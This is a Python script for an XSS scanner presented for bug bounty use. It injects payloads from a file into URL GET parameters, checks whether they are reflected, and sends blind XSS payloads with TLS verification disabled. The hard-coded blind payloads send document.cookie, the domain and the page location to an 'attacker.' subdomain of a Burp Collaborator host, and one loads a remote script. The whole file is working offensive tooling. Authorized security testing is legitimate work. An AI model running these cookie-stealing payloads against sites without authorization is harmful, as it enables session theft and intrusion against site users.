# XSS Scanner in Python
# This script is designed for educational purposes and bug bounty activities.
# It injects XSS payloads into GET parameters of URLs and checks for reflections.
# It also injects blind XSS payloads targeting a Burp Collaborator domain.

import requests
import urllib.parse
from colorama import init, Fore, Style
import time
import argparse

# Initialize colorama for colored output in the terminal
init(autoreset=True)

# --- Configuration ---
# Burp Collaborator domain (replace with your actual domain)
COLLABORATOR_DOMAIN = "yourburpcollaboratordomain.oastify.com"

# File to save reflected XSS vulnerabilities
REFLECTED_XSS_FILE = "reflected_xss.txt"
# File to save blind XSS attempts (for manual verification via Collaborator)
BLIND_XSS_ATTEMPTS_FILE = "blind_xss_attempts.txt"

# --- Helper Functions ---

def read_file_lines(filename):
    """
    Reads lines from a file and returns them as a list.
    Removes trailing newline characters.
    """
    try:
        with open(filename, 'r', encoding='utf-8') as f:
            lines = [line.strip() for line in f.readlines()]
        return lines
    except FileNotFoundError:
        print(f"{Fore.RED}[!] Error: File '{filename}' not found.")
        return []

def generate_payload_urls(base_url, payloads):
    """
    Generates a list of URLs with XSS payloads injected into GET parameters.
    It replaces the value of each GET parameter with each payload.
    """
    payload_urls = []
    parsed_url = urllib.parse.urlparse(base_url)
    query_params = urllib.parse.parse_qs(parsed_url.query)

    if not query_params:
        # If no GET parameters, try appending payloads directly (less common for reflection)
        for payload in payloads:
            # Simple append - might not be effective if the page doesn't use path for reflection
            if '?' not in base_url:
                 payload_urls.append(f"{base_url}?q={urllib.parse.quote_plus(payload)}")
            else:
                 payload_urls.append(f"{base_url}&q={urllib.parse.quote_plus(payload)}")
        return payload_urls


    # Iterate through each parameter in the URL
    for param_name in query_params.keys():
        original_values = query_params[param_name] # Can be a list if param appears multiple times

        for payload in payloads:
            # Create a copy of the original query parameters
            temp_params = query_params.copy()
            # Replace the current parameter's value with the payload
            # We replace all occurrences if the parameter is listed multiple times
            temp_params[param_name] = [payload] * len(original_values)

            # Reconstruct the query string
            new_query_string = urllib.parse.urlencode(temp_params, doseq=True)
            # Reconstruct the full URL
            new_url = urllib.parse.urlunparse(
                (parsed_url.scheme, parsed_url.netloc, parsed_url.path, parsed_url.params, new_query_string, parsed_url.fragment)
            )
            payload_urls.append(new_url)
    return payload_urls

# --- Core Scanning Logic ---

def scan_url(base_url, payloads, blind_payloads, user_agent="XSSScanner/1.0", delay=0):
    """
    Scans a single URL for reflected and blind XSS vulnerabilities.
    """
    print(f"{Style.BRIGHT}[*] Scanning URL: {base_url}")
    headers = {"User-Agent": user_agent}

    # 1. Test for Reflected XSS
    print(f"{Fore.CYAN}  [-] Testing for Reflected XSS...")
    reflected_found_for_url = False
    generated_reflected_urls = generate_payload_urls(base_url, payloads)

    if not generated_reflected_urls:
        print(f"{Fore.YELLOW}  [!] No GET parameters found in {base_url} to inject reflected payloads, or an issue occurred.")

    for payload_url in generated_reflected_urls:
        original_payload = ""
        # Extract the payload part from the URL for accurate checking
        # This logic assumes the payload is the last part of a parameter's value
        try:
            parsed_payload_url = urllib.parse.urlparse(payload_url)
            query_params_payload = urllib.parse.parse_qs(parsed_payload_url.query)
            for k, v_list in query_params_payload.items():
                for v_item in v_list: # v_list can have multiple values for the same param
                    if v_item in payloads: # Check if this value is one of our payloads
                        original_payload = v_item
                        break
                if original_payload:
                    break
        except Exception as e:
            print(f"{Fore.RED}  [!] Error parsing payload from URL {payload_url}: {e}")
            continue

        if not original_payload:
            # Fallback if direct payload extraction fails (e.g. payload was modified by urlencode)
            # This is a simple heuristic
            for p in payloads:
                if urllib.parse.quote_plus(p) in payload_url: # Check for URL-encoded version
                    original_payload = p
                    break
            if not original_payload:
                 # If still not found, it might be due to complex encoding or structure
                 # For simplicity, we'll skip exact reflection check if payload isn't easily found
                 # A more robust solution would decode all params and check
                 print(f"{Fore.YELLOW}  [!] Could not reliably extract original payload from {payload_url} for exact reflection check. Manual check advised.")
                 # continue # Or proceed with a less precise check


        try:
            print(f"{Fore.BLUE}    [*] Trying payload: {original_payload[:50]}... (URL: {payload_url[:100]}...)")
            response = requests.get(payload_url, headers=headers, timeout=10, verify=False) # verify=False for simplicity, handle SSL cert issues

            # Check if the payload is reflected in the response body
            # We use original_payload because response.text is decoded
            if original_payload and original_payload in response.text:
                print(f"{Fore.GREEN}{Style.BRIGHT}  [+] Reflected XSS Potentially Found!")
                print(f"{Fore.GREEN}    URL: {payload_url}")
                print(f"{Fore.GREEN}    Payload: {original_payload}")
                with open(REFLECTED_XSS_FILE, "a", encoding='utf-8') as f:
                    f.write(f"URL: {payload_url}\nPayload: {original_payload}\n---\n")
                reflected_found_for_url = True

            if delay > 0:
                time.sleep(delay)

        except requests.exceptions.RequestException as e:
            print(f"{Fore.RED}    [!] Error during request to {payload_url}: {e}")
        except Exception as e:
            print(f"{Fore.RED}    [!] An unexpected error occurred: {e}")


    if not reflected_found_for_url and generated_reflected_urls:
        print(f"{Fore.YELLOW}  [-] No reflected XSS found for {base_url} with given payloads.")
    elif not generated_reflected_urls and not reflected_found_for_url :
        print(f"{Fore.YELLOW}  [-] Skipping reflected XSS for {base_url} as no injection points were generated.")


    # 2. Inject Blind XSS Payloads
    print(f"{Fore.CYAN}  [-] Injecting Blind XSS Payloads...")
    blind_attempted_for_url = False
    generated_blind_urls = generate_payload_urls(base_url, blind_payloads)

    if not generated_blind_urls:
        print(f"{Fore.YELLOW}  [!] No GET parameters found in {base_url} to inject blind payloads, or an issue occurred.")


    for blind_payload_url in generated_blind_urls:
        # Extract the specific blind payload used for logging
        current_blind_payload = ""
        try:
            parsed_blind_url = urllib.parse.urlparse(blind_payload_url)
            query_params_blind = urllib.parse.parse_qs(parsed_blind_url.query)
            for k, v_list in query_params_blind.items():
                for v_item in v_list:
                    if COLLABORATOR_DOMAIN in v_item: # Check if this value contains our collaborator domain
                        current_blind_payload = v_item
                        break
                if current_blind_payload:
                    break
        except Exception as e:
            print(f"{Fore.RED}  [!] Error parsing blind payload from URL {blind_payload_url}: {e}")
            # Fallback: try to find it directly in the list of blind_payloads
            for bp in blind_payloads:
                if urllib.parse.quote_plus(bp) in blind_payload_url:
                    current_blind_payload = bp
                    break
            if not current_blind_payload:
                print(f"{Fore.YELLOW}  [!] Could not reliably extract blind payload from {blind_payload_url}.")
                # Use a generic placeholder if extraction fails
                current_blind_payload = f"GenericBlindPayload@{COLLABORATOR_DOMAIN}"


        try:
            print(f"{Fore.BLUE}    [*] Sending Blind XSS: {current_blind_payload[:60]}... (URL: {blind_payload_url[:100]}...)")
            # For blind XSS, we typically don't need to check the response
            # We just send the request and check Burp Collaborator later
            requests.get(blind_payload_url, headers=headers, timeout=10, verify=False)

            with open(BLIND_XSS_ATTEMPTS_FILE, "a", encoding='utf-8') as f:
                f.write(f"Timestamp: {time.ctime()}\nURL: {blind_payload_url}\nPayload Sent: {current_blind_payload}\n---\n")
            blind_attempted_for_url = True

            if delay > 0:
                time.sleep(delay)

        except requests.exceptions.RequestException as e:
            print(f"{Fore.RED}    [!] Error during blind XSS request to {blind_payload_url}: {e}")
        except Exception as e:
            print(f"{Fore.RED}    [!] An unexpected error occurred with blind XSS attempt: {e}")

    if blind_attempted_for_url:
        print(f"{Fore.GREEN}  [+] Blind XSS payloads sent for {base_url}. Check your Collaborator client.")
    elif not generated_blind_urls and not blind_attempted_for_url:
         print(f"{Fore.YELLOW}  [-] Skipping blind XSS for {base_url} as no injection points were generated.")
    else:
        print(f"{Fore.YELLOW}  [-] No blind XSS payloads were sent for {base_url} (either no params or an error).")


# --- Main Execution ---

def main():
    """
    Main function to parse arguments and orchestrate the scanning process.
    """
    # Update collaborator domain if provided via CLI
    global COLLABORATOR_DOMAIN # Declare global at the beginning of the function

    parser = argparse.ArgumentParser(description="Advanced XSS Scanner for Bug Bounty Hunters")
    parser.add_argument("-u", "--urls-file", required=True, help="File containing target URLs (one per line)")
    parser.add_argument("-p", "--payloads-file", required=True, help="File containing XSS payloads for reflection (one per line)")
    parser.add_argument("-ua", "--user-agent", default="XSSScanner/1.0", help="Custom User-Agent string")
    parser.add_argument("-d", "--delay", type=float, default=0, help="Delay in seconds between requests (optional)")
    # Use the global COLLABORATOR_DOMAIN for the default value and help string
    parser.add_argument("-c", "--collaborator", default=COLLABORATOR_DOMAIN, help=f"Your Burp Collaborator domain (default: {COLLABORATOR_DOMAIN})")

    args = parser.parse_args()

    if args.collaborator and args.collaborator != "yourburpcollaboratordomain.oastify.com":
        COLLABORATOR_DOMAIN = args.collaborator # Assign to the global
        print(f"{Fore.BLUE}[i] Using Burp Collaborator domain: {COLLABORATOR_DOMAIN}")
    elif COLLABORATOR_DOMAIN == "yourburpcollaboratordomain.oastify.com":
        print(f"{Fore.RED}{Style.BRIGHT}[!] CRITICAL: Default Burp Collaborator domain is set. Please use the -c argument or change it in the script.")
        print(f"{Fore.RED}{Style.BRIGHT}    Example: python xss_scanner.py -u urls.txt -p payloads.txt -c youractualdomain.oastify.com")
        return


    target_urls = read_file_lines(args.urls_file)
    xss_payloads = read_file_lines(args.payloads_file)

    if not target_urls:
        print(f"{Fore.RED}[!] No URLs to scan. Exiting.")
        return
    if not xss_payloads:
        print(f"{Fore.RED}[!] No XSS payloads loaded. Exiting.")
        return

    # Generate Blind XSS Payloads using the Collaborator domain
    # These are examples; more sophisticated ones can be crafted
    blind_xss_payloads = [
        f"<script src=//attacker.{COLLABORATOR_DOMAIN}/script.js></script>",
        f"<img src=x onerror=this.src='//attacker.{COLLABORATOR_DOMAIN}/?c='+document.cookie>",
        f"<iframe src=javascript:fetch('//attacker.{COLLABORATOR_DOMAIN}/?d='+document.domain)></iframe>",
        f"'\"><script>fetch('//attacker.{COLLABORATOR_DOMAIN}/?l='+location)</script>",
        f"<scr<script>ipt>alert(document.domain+' .{COLLABORATOR_DOMAIN}')</scr<script>ipt>" # Basic alert for testing, not truly blind
    ]

    print(f"{Style.BRIGHT}\n--- XSS Scanner Initialized ---")
    print(f"[*] URLs to scan: {len(target_urls)}")
    print(f"[*] Reflected XSS Payloads loaded: {len(xss_payloads)}")
    print(f"[*] Blind XSS Payloads generated: {len(blind_xss_payloads)}")
    print(f"[*] User-Agent: {args.user_agent}")
    print(f"[*] Delay between requests: {args.delay}s")
    print(f"[*] Reflected XSS will be saved to: {REFLECTED_XSS_FILE}")
    print(f"[*] Blind XSS attempts will be saved to: {BLIND_XSS_ATTEMPTS_FILE}")
    print(f"--- Starting Scan ---\n")

    # Disable requests warnings about insecure HTTPS requests if verify=False is used
    requests.packages.urllib3.disable_warnings(requests.packages.urllib3.exceptions.InsecureRequestWarning)

    for url in target_urls:
        if not url.startswith(('http://', 'https://')):
            print(f"{Fore.YELLOW}[!] Skipping invalid URL (missing scheme http/https): {url}")
            continue
        scan_url(url, xss_payloads, blind_xss_payloads, args.user_agent, args.delay)
        print("-" * 50) # Separator between URL scans

    print(f"{Style.BRIGHT}\n--- Scan Finished ---")
    print(f"[*] Check '{REFLECTED_XSS_FILE}' for potential reflected XSS.")
    print(f"[*] Check '{BLIND_XSS_ATTEMPTS_FILE}' and your Burp Collaborator client for blind XSS results.")

if __name__ == "__main__":
    main()
